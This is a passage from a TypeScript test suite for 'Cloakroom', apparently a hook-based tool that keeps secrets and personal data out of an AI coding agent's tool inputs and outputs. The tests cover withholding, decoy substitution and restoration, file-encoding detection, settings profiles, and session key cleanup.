          const out = await run(tool, { [field]: SECRET, ...beside });
          check(out[field]);
        }
      }
    });

    it.each([
      ['no MIME type', {}],
      ['a text MIME type', { mimeType: 'text/plain' }],
      ['a non-string MIME type', { mimeType: 1 }],
      ['the MIME type on the parent only', { inner: { mimeType: 'image/png' } }],
    ])('checks base64-looking data with %s', (_name, beside) => {
      const res: any = hookFailClosed(event('mcp__a__b', { data: 'iVBORw0KGgo=', ...beside }), 'slow');
      expect(updatedOf(res).data).toContain('withheld');
    });

    it('handles a multi-megabyte encoded value', () => {
      const big = 'QUJD '.repeat(1_000_000);
      expect(hookFailClosed(event('Read', { base64: big }), 'slow')).toBeNull();
      const res = hookFailClosed(event('Read', { base64: `${big}!` }), 'slow');
      expect(updatedOf(res).base64).toContain('withheld');
    }, 30_000);
  });

  describe('shape and results', () => {
    const mixed = () => ({
      z: SECRET,
      n: 3,
      yes: true,
      no: false,
      nothing: null,
      emptyList: [] as unknown[],
      emptyObject: {},
      empty: '',
      list: [SECRET, '', 0, null, false, [SECRET, []], { b: SECRET, a: 'fine' }],
      '10.9.9.9': 'key stays',
      filePath: '/srv/a',
    });
    const shape = (v: unknown): unknown => {
      if (Array.isArray(v)) return v.map(shape);
      if (v && typeof v === 'object') return Object.entries(v).map(([k, x]) => [k, shape(x)]);
      return typeof v === 'string' ? 'string' : v;
    };

    it.each(BOTH)('%s keeps keys, order, lengths, types and the input', async (_m, run, check) => {
      const input = mixed();
      const out = await run('Bash', input);
      expect(input).toEqual(mixed());
      expect(shape(out)).toEqual(shape(mixed()));
      check(out.z);
      check(out.list[0]);
      check(out.list[5][0]);
      check(out.list[6].b);
      expect(out.empty).toBe('');
      expect(out.list[1]).toBe('');
      expect(out.filePath).toBe('/srv/a');
    });

    it('keeps a __proto__ key from parsed JSON as an ordinary key', async () => {
      const out = await guard('mcp__a__b', JSON.parse(`{"__proto__":{"note":"${SECRET}"}}`));
      expect(Object.keys(out)).toEqual(['__proto__']);
      expectWithheld(Object.getOwnPropertyDescriptor(out, '__proto__')!.value.note);
    });

    it('counts an empty string as checked, and kept fields and numbers as not', async () => {
      expect(await hookSanitize(event('Bash', { stdout: '' }))).not.toBeNull();
      expect(hookFailClosed(event('Bash', { stdout: '' }), 'slow')).not.toBeNull();
      const none = { filePath: '/srv/a', filenames: ['b'], type: 'x', n: 1, ok: true, z: null };
      expect(await hookSanitize(event('Read', none))).toBeNull();
      expect(hookFailClosed(event('Read', none), 'slow')).toBeNull();
    });

    it('gives one value the same decoy in every field, restorable afterwards', async () => {
      const out = await sanitize('Bash', { stdout: SECRET, returnCodeInterpretation: SECRET, more: [SECRET] });
      expectDecoyed(out.stdout);
      expect(out.returnCodeInterpretation).toBe(out.stdout);
      expect(out.more[0]).toBe(out.stdout);
      const res: any = await hookRestore({ tool_name: 'Write', tool_input: { content: out.more[0] } });
      expect(res.hookSpecificOutput.updatedInput.content).toBe(SECRET);
    });

    it('withholds every non-empty checked string when one holds a secret', async () => {
      const out = await guard('Bash', { stdout: 'fine', other: SECRET, stderr: '', filePath: '/srv/a' });
      expectWithheld(out.stdout);
      expect(out.other).toBe(out.stdout);
      expect(out.stderr).toBe('');
      expect(out.filePath).toBe('/srv/a');
    });

    it('leaves a clean response alone in guard, even with a secret in a kept field', async () => {
      expect(await hookGuard(event('Read', { ...notebook(), file: { filePath: SECRET, note: 'ok' } }))).toBeNull();
    });

    it('withholds newly checked fields and keeps paths when the session env is missing', async () => {
      delete process.env.CLOAK_SESSION_BRIDGE;
      delete process.env.CLOAK_PASS;
      const out = await sanitize('Read', notebook());
      expectWithheld(out.file.cells[0].source);
      expect(out.type).toBe('notebook');
      expect(out.file.filePath).toBe('/srv/n.ipynb');
      expect(out.file.cells[0]).toMatchObject({ cellType: 'code', cell_id: 'c1', language: 'python' });
    });

    it('uses the MCP list on the fail-closed path', () => {
      const resp = { path: SECRET, type: 'text' };
      const mcp = updatedOf(hookFailClosed(event('mcp__a__b', resp), 'slow'));
      expectWithheld(mcp.path);
      expect(mcp.type).toBe('text');
      expect(hookFailClosed(event('Read', resp), 'slow')).toBeNull();
    });
  });

  describe('PowerShell', () => {
    const resp = { stdout: SECRET, stderr: '', interrupted: false };

    it.each(BOTH)('%s checks successful output', async (_m, run, check) => {
      const out = await run('PowerShell', resp);
      check(out.stdout);
      expect(out.stderr).toBe('');
      expect(out.interrupted).toBe(false);
    });

    it('gets no command rewrite, and only the warning after a failure', async () => {
      const call = { hook_event_name: 'PreToolUse', tool_name: 'PowerShell', tool_input: { command: 'exit 1' } };
      expect(await hookCommand(call)).toBeNull();
      const failed = { hook_event_name: 'PostToolUseFailure', tool_name: 'PowerShell', error: SECRET };
      const res: any = await runHookMode({ mode: 'sanitize', evt: failed });
      expect(Object.keys(res.hookSpecificOutput).sort()).toEqual(['additionalContext', 'hookEventName']);
      expect(JSON.stringify(res)).not.toContain('10.9.9.9');
    });

    it('restores decoys into a command only with approval, without an exit-code line', async () => {
      const ip = await decoyIp();
      const res: any = await hookRestore({ tool_name: 'PowerShell', tool_input: { command: `ping ${ip}` } });
      expect(res.hookSpecificOutput.permissionDecision).toBe('ask');
      expect(res.hookSpecificOutput.updatedInput.command).toBe('ping 10.9.9.9');
    });
  });
});

describe('shipped Claude Code profiles', () => {
  const load = async (name: string): Promise<any> =>
    JSON.parse(await readFile(join('integrations', 'claude-code', `settings.${name}.json`), 'utf8'));
  const matches = (matcher: string, tool: string) => new RegExp(`^(?:${matcher})$`).test(tool);
  const entry = (matcher: string, command: string) => ({
    matcher,
    hooks: [{ type: 'command', command, timeout: 30 }],
  });

  it.each(['guard', 'transparent'])('%s profile has the new entries and the marker rule', async (name) => {
    const p = await load(name);
    const mode = name === 'guard' ? 'guard' : 'sanitize';
    expect(p.permissions.allow).toEqual([`Bash(${EXIT_MARKER})`]);

    const bash = p.hooks.PreToolUse.filter((e: any) => matches(e.matcher, 'Bash'));
    expect(bash).toHaveLength(1);
    expect(bash[0]).toMatchObject(entry('Bash|PowerShell', 'cloak hook command'));

    expect(p.hooks.PostToolUseFailure).toEqual([entry('Bash|PowerShell|Grep|mcp__.*', `cloak hook ${mode}`)]);

    for (const tool of ['Bash', 'Grep', 'TaskOutput', 'BashOutput', 'mcp__a__b']) {
      expect(p.hooks.PostToolUse.some((e: any) => matches(e.matcher, tool)), tool).toBe(true);
    }
    const kept = name === 'guard' ? entry('Read', 'cloak hook guard') : entry('Write|Edit', 'cloak hook restore');
    expect(p.hooks.PreToolUse).toContainEqual(kept);
  });

  it.each(['guard', 'transparent'])('%s profile matches PowerShell wherever it matches Bash', async (name) => {
    const p = await load(name);
    for (const [event, entries] of Object.entries<any[]>(p.hooks)) {
      for (const e of entries) {
        if (e.matcher === undefined) continue;
        expect(matches(e.matcher, 'PowerShell'), `${event} ${e.matcher}`).toBe(matches(e.matcher, 'Bash'));
      }
    }
    const pre = (tool: string) => p.hooks.PreToolUse.filter((e: any) => matches(e.matcher, tool));
    expect(pre('PowerShell')).toHaveLength(1);
    expect(pre('PowerShell')[0]).toBe(pre('Bash')[0]);
  });

  it.each([
    [
      'guard',
      {
        PreToolUse: [
          ['Read', 'cloak hook guard'],
          ['Bash|PowerShell', 'cloak hook command'],
        ],
        PostToolUse: [['Bash|PowerShell|Grep|TaskOutput|BashOutput|mcp__.*', 'cloak hook guard']],
        PostToolUseFailure: [['Bash|PowerShell|Grep|mcp__.*', 'cloak hook guard']],
      },
    ],
    [
      'transparent',
      {
        PreToolUse: [
          ['Write|Edit', 'cloak hook restore'],
          ['Bash|PowerShell', 'cloak hook command'],
        ],
        PostToolUse: [['Read|Bash|PowerShell|Grep|TaskOutput|BashOutput|mcp__.*', 'cloak hook sanitize']],
        PostToolUseFailure: [['Bash|PowerShell|Grep|mcp__.*', 'cloak hook sanitize']],
      },
    ],
  ])('%s profile has exactly the expected matchers and commands', async (name, expected) => {
    const p = await load(name);
    for (const [event, entries] of Object.entries(expected)) {
      expect(p.hooks[event].map((e: any) => [e.matcher, e.hooks[0].command]), event).toEqual(entries);
    }
  });
});

describe('hook guard (PreToolUse)', () => {
  it('denies reading a file that contains secrets', async () => {
    const f = join(dir, 'secrets.txt');
    await writeFile(f, SECRET, 'utf8');
    const resp = await hookGuard({ tool_name: 'Read', tool_input: { file_path: f } });
    expect((resp as any).hookSpecificOutput.permissionDecision).toBe('deny');
  });

  it('allows (no-op) a clean file', async () => {
    const f = join(dir, 'clean.txt');
    await writeFile(f, 'nothing sensitive here', 'utf8');
    expect(await hookGuard({ tool_name: 'Read', tool_input: { file_path: f } })).toBeNull();
  });

  it('FAILS CLOSED on an internal error: denies the read instead of allowing it', async () => {
    const sub = join(dir, 'a-directory');
    await mkdir(sub);
    // readFile on a directory throws EISDIR inside the guard
    const resp = await hookGuard({ tool_name: 'Read', tool_input: { file_path: sub } });
    expect((resp as any).hookSpecificOutput.permissionDecision).toBe('deny');
  });

  it('does NOT trip on a file of Cloakroom decoys (already-sanitized content)', async () => {
    const f = join(dir, 'sanitized.txt');
    await writeFile(f, 'peer 203.0.113.9 mail alex.chen@example.net ssn 923-59-5676', 'utf8');
    expect(await hookGuard({ tool_name: 'Read', tool_input: { file_path: f } })).toBeNull();
  });

  const BOM8 = Buffer.from([0xef, 0xbb, 0xbf]);
  const BOM16LE = Buffer.from([0xff, 0xfe]);
  const BOM16BE = Buffer.from([0xfe, 0xff]);
  const u8 = (s: string) => Buffer.from(s, 'utf8');
  const le = (s: string) => Buffer.from(s, 'utf16le');
  const be = (s: string) => Buffer.from(s, 'utf16le').swap16();
  const cat = (...b: Buffer[]) => Buffer.concat(b);

  async function read(name: string, bytes: Buffer) {
    const f = join(dir, name);
    await writeFile(f, bytes);
    const resp = await hookGuard({ tool_name: 'Read', tool_input: { file_path: f } });
    const out = (resp as any)?.hookSpecificOutput;
    return {
      f,
      resp,
      decision: out?.permissionDecision as string | undefined,
      reason: (out?.permissionDecisionReason ?? '') as string,
    };
  }

  async function expectSecretDenial(name: string, bytes: Buffer) {
    const r = await read(name, bytes);
    expect(r.decision).toBe('deny');
    expect(r.reason).toContain('IPV4');
    expect(r.reason).toContain('EMAIL');
  }

  it.each([
    ['UTF-16LE with a byte-order mark', cat(BOM16LE, le(SECRET))],
    ['UTF-16BE with a byte-order mark', cat(BOM16BE, be(SECRET))],
    ['UTF-16LE without a byte-order mark', le(SECRET)],
    ['UTF-16BE without a byte-order mark', be(SECRET)],
    ['UTF-8 with a byte-order mark', cat(BOM8, u8(SECRET))],
  ])('denies secrets in %s', async (_name, bytes) => {
    await expectSecretDenial('a.txt', bytes);
  });

  const CLEAN = 'nothing sensitive here';
  it.each([
    ['UTF-8 with a byte-order mark', cat(BOM8, u8(CLEAN))],
    ['UTF-16LE with a byte-order mark', cat(BOM16LE, le(CLEAN))],
    ['UTF-16BE with a byte-order mark', cat(BOM16BE, be(CLEAN))],
    ['UTF-16LE without a byte-order mark', le(CLEAN)],
    ['UTF-16BE without a byte-order mark', be(CLEAN)],
  ])('allows clean text in %s', async (_name, bytes) => {
    expect((await read('a.txt', bytes)).resp).toBeNull();
  });

  it('allows a UTF-16LE file holding only Cloakroom decoys', async () => {
    const decoys = 'peer 203.0.113.9 mail alex.chen@example.net ssn 923-59-5676';
    expect((await read('a.txt', cat(BOM16LE, le(decoys)))).resp).toBeNull();
  });

  it.each(['report.pdf', 'REPORT.PDF', 'report'])('denies a PDF named %s', async (name) => {
    const r = await read(name, u8('%PDF-1.7\n'));
    expect(r.decision).toBe('deny');
    expect(r.reason).toBe(
      `Cloakroom: ${r.f} is a PDF, which cannot be scanned for PII/secrets. Extract the text first (e.g. with pdftotext) and use the text file instead.`,
    );
  });

  const BINARY = Buffer.from([0, 0, 0, 13, 0x49, 0x48, 0x44, 0x52, 0, 0, 0xff, 0x80, 0, 1, 0]);
  it.each([
    ['a.png', Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a])],
    ['a.jpg', Buffer.from([0xff, 0xd8, 0xff, 0xe0])],
    ['a.JPEG', Buffer.from([0xff, 0xd8, 0xff, 0xe1])],
    ['a.gif', u8('GIF87a')],
    ['b.gif', u8('GIF89a')],
    ['a.webp', cat(u8('RIFF'), Buffer.from([0x24, 0, 0, 0]), u8('WEBP'))],
    ['mismatch.jpg', Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a])],
  ])('allows the image %s', async (name, signature) => {
    expect((await read(name, cat(signature, BINARY))).resp).toBeNull();
  });

  it.each([
    ['data.bin', Buffer.from(Array.from({ length: 2048 }, (_, i) => i % 256))],
    ['zeros.dat', Buffer.alloc(512)],
  ])('denies %s as not readable as text', async (name, bytes) => {
    const r = await read(name, bytes);
    expect(r.decision).toBe('deny');
    expect(r.reason).toBe(
      `Cloakroom: ${r.f} cannot be read as UTF-8 or UTF-16 text, so it cannot be scanned for PII/secrets. Convert it to UTF-8 text first.`,
    );
  });

  const LONG = 'all services healthy\n'.repeat(150);

  it('allows a long clean UTF-8 file with one stray NUL', async () => {
    expect((await read('a.log', u8(`${LONG}\0${LONG}`))).resp).toBeNull();
  });

  it.each([0, 1])('denies secrets in a UTF-8 file with a stray NUL (length parity %i)', async (parity) => {
    let text = `${LONG}\0${LONG}${SECRET}`;
    if (Buffer.byteLength(text) % 2 !== parity) text += '\n';
    expect(Buffer.byteLength(text) % 2).toBe(parity);
    await expectSecretDenial('a.log', u8(text));
  });

  it('denies UTF-8 text followed by a UTF-16LE section', async () => {
    expect(u8(LONG).length).toBeGreaterThan(2000);
    const r = await read('a.log', cat(u8(LONG), le(SECRET)));
    expect(r.decision).toBe('deny');
  });

  it('denies UTF-8 secrets followed by a long UTF-16LE section', async () => {
    const r = await read('a.log', cat(u8(SECRET), le(LONG)));
    expect(r.decision).toBe('deny');
  });

  it.each([
    ['FE FF', BOM16BE],
    ['FF FE', BOM16LE],
  ])('denies UTF-8 secrets after the bytes %s', async (_name, mark) => {
    // both lengths, so the lenient UTF-16 decode is seen with and without a trailing byte
    for (const tail of ['', '\n']) {
      const r = await read('a.txt', cat(mark, u8(SECRET + tail)));
      expect(r.decision).toBe('deny');
    }
  });

  it('denies plain text secrets in a file with an image extension', async () => {
    await expectSecretDenial('notes.png', u8(SECRET));
  });

  it('allows an empty file and a missing file', async () => {
    expect((await read('empty.txt', Buffer.alloc(0))).resp).toBeNull();
    expect(await hookGuard({ tool_name: 'Read', tool_input: { file_path: join(dir, 'missing') } })).toBeNull();
  });
});

describe('hook guard (PostToolUse output — the shell bypass)', () => {
  it('withholds Bash output that carries real secrets', async () => {
    const resp = await hookGuard({
      hook_event_name: 'PostToolUse',
      tool_name: 'Bash',
      tool_response: { stdout: SECRET, stderr: '' },
    });
    const updated = (resp as any).hookSpecificOutput.updatedToolOutput;
    expect(updated.stdout).not.toContain('10.9.9.9');
    expect(updated.stdout).toContain('cloak guard');
    expect(updated.stderr).toBe(''); // empty fields untouched
  });

  it('withholds MCP tool output (content-array shape) that carries secrets', async () => {
    const resp = await hookGuard({
      hook_event_name: 'PostToolUse',
      tool_name: 'mcp__crm__lookup_customer',
      tool_response: [{ type: 'text', text: 'customer ssn 521-22-1234, email jo.smith@bank.com' }],
    });
    const updated = (resp as any).hookSpecificOutput.updatedToolOutput;
    expect(updated[0].type).toBe('text');
    expect(updated[0].text).toContain('cloak guard');
    expect(updated[0].text).not.toContain('521-22-1234');
  });

  it('passes clean output through untouched (no-op)', async () => {
    const resp = await hookGuard({
      hook_event_name: 'PostToolUse',
      tool_name: 'Bash',
      tool_response: { stdout: 'all tests passed', stderr: '' },
    });
    expect(resp).toBeNull();
  });

  it('passes decoy-bearing output through — sanitized text must not re-trip the guard', async () => {
    const resp = await hookGuard({
      hook_event_name: 'PostToolUse',
      tool_name: 'Bash',
      tool_response: { stdout: 'login from 198.51.100.7 by casey.rivera@example.net', stderr: '' },
    });
    expect(resp).toBeNull();
  });
});

describe('session key cache', () => {
  it('creates a 0600 keyfile on first use and still round-trips on later calls', async () => {
    const { stat } = await import('node:fs/promises');
    await hookSanitize({ tool_name: 'Bash', tool_response: { stdout: SECRET, stderr: '' } });
    const keyPath = process.env.CLOAK_SESSION_BRIDGE + '.key';
    const st = await stat(keyPath);
    expect(st.mode & 0o777).toBe(0o600);
    // Second call must reuse the cached key and keep decoys consistent.
    const again = await hookSanitize({ tool_name: 'Bash', tool_response: { stdout: `retry ${SECRET}`, stderr: '' } });
    const out = (again as any).hookSpecificOutput.updatedToolOutput.stdout as string;
    expect(out).not.toContain('10.9.9.9');
  });

  it('recovers from a corrupt keyfile by re-deriving', async () => {
    await hookSanitize({ tool_name: 'Bash', tool_response: { stdout: SECRET, stderr: '' } });
    await writeFile(process.env.CLOAK_SESSION_BRIDGE + '.key', 'garbage', 'utf8');
    const resp = await hookSanitize({ tool_name: 'Bash', tool_response: { stdout: SECRET, stderr: '' } });
    const out = (resp as any).hookSpecificOutput.updatedToolOutput.stdout as string;
    expect(out).not.toContain('10.9.9.9');
    expect(out).not.toContain('withheld'); // recovered, not failed-closed
  });
});

describe('hook end (SessionEnd)', () => {
  it('deletes the session keyfile and keeps the bridge, which still unlocks with the passphrase', async () => {
    const { stat } = await import('node:fs/promises');
    const { existsSync } = await import('node:fs');
    const san = await hookSanitize({ tool_name: 'Bash', tool_response: { stdout: SECRET, stderr: '' } });
    const decoyed = (san as any).hookSpecificOutput.updatedToolOutput.stdout as string;
    const keyPath = process.env.CLOAK_SESSION_BRIDGE + '.key';
    await stat(keyPath);

    expect(await hookEnd()).toBe(0);
    expect(existsSync(keyPath)).toBe(false);
    expect(existsSync(process.env.CLOAK_SESSION_BRIDGE!)).toBe(true);

    // A resumed session re-derives from the passphrase and restores as before.
    const res = await hookRestore({ tool_name: 'Write', tool_input: { file_path: '/tmp/x', content: decoyed } });
    expect((res as any).hookSpecificOutput.updatedInput.content).toBe(SECRET);
  });

  it('is a no-op without a keyfile or without the session env', async () => {
    expect(await hookEnd()).toBe(0);
    delete process.env.CLOAK_SESSION_BRIDGE;
    expect(await hookEnd()).toBe(0);
  });

  const UUID = '11111111-2222-4333-8444-555555555555';

  it('deletes the keyfile and both forms of its leftover temp files', async () => {
    const { existsSync } = await import('node:fs');
    const bridge = process.env.CLOAK_SESSION_BRIDGE!;
    const doomed = [`${bridge}.key`, `${bridge}.key.${UUID}.tmp`, `${bridge}.key.1234-0.tmp`];
    for (const p of [bridge, ...doomed]) await writeFile(p, 'x');

    expect(await hookEnd()).toBe(0);
    expect(doomed.filter((p) => existsSync(p))).toEqual([]);
    expect(existsSync(bridge)).toBe(true);
  });

  it('deletes leftover temp files with no keyfile and no passphrase', async () => {
    const { existsSync } = await import('node:fs');
    const tmp = `${process.env.CLOAK_SESSION_BRIDGE}.key.${UUID}.tmp`;
    await writeFile(tmp, 'x');
    delete process.env.CLOAK_PASS;

    expect(await hookEnd()).toBe(0);
    expect(existsSync(tmp)).toBe(false);
  });

  it('keeps every other file next to the bridge', async () => {
    const { existsSync } = await import('node:fs');
    await mkdir(join(dir, 'sub'));
    await mkdir(join(dir, `session.cloak.key.${UUID}.tmp`));
    const files = [
      `session.cloak.${UUID}.tmp`,
      `other.cloak.key.${UUID}.tmp`,
      `my-session.cloak.key.${UUID}.tmp`,
      'session.cloak.key.notes.tmp',
      `session.cloak.key.${UUID}.tmp.bak`,
      `session.cloak.key.${UUID}x.tmp`,
      'session.cloak.lock',
      join('sub', `session.cloak.key.${UUID}.tmp`),
    ].map((n) => join(dir, n));
    for (const p of files) await writeFile(p, 'x');

    expect(await hookEnd()).toBe(0);
    expect(files.filter((p) => !existsSync(p))).toEqual([]);
    expect(existsSync(join(dir, `session.cloak.key.${UUID}.tmp`))).toBe(true);
  });

  it('returns 1 with one stderr line and still deletes temp files when the keyfile cannot be deleted', async () => {
    const { existsSync } = await import('node:fs');
    const bridge = process.env.CLOAK_SESSION_BRIDGE!;
    const tmp = `${bridge}.key.${UUID}.tmp`;
    await mkdir(`${bridge}.key`);
    await writeFile(tmp, 'x');

    const stderr = vi.spyOn(process.stderr, 'write').mockImplementation(() => true);
    let code: number;
    let written: string;
    try {
      code = await hookEnd();
      written = stderr.mock.calls.map((c) => String(c[0])).join('');
    } finally {
      stderr.mockRestore();
    }
    expect(code).toBe(1);
    expect(written).toMatch(/^cloak hook end: could not delete every session key file: [^\n]+\n$/);
    expect(existsSync(tmp)).toBe(false);
  });

  it('returns 0 when the bridge directory does not exist', async () => {
    process.env.CLOAK_SESSION_BRIDGE = join(dir, 'missing', 'session.cloak');
    expect(await hookEnd()).toBe(0);
  });
});
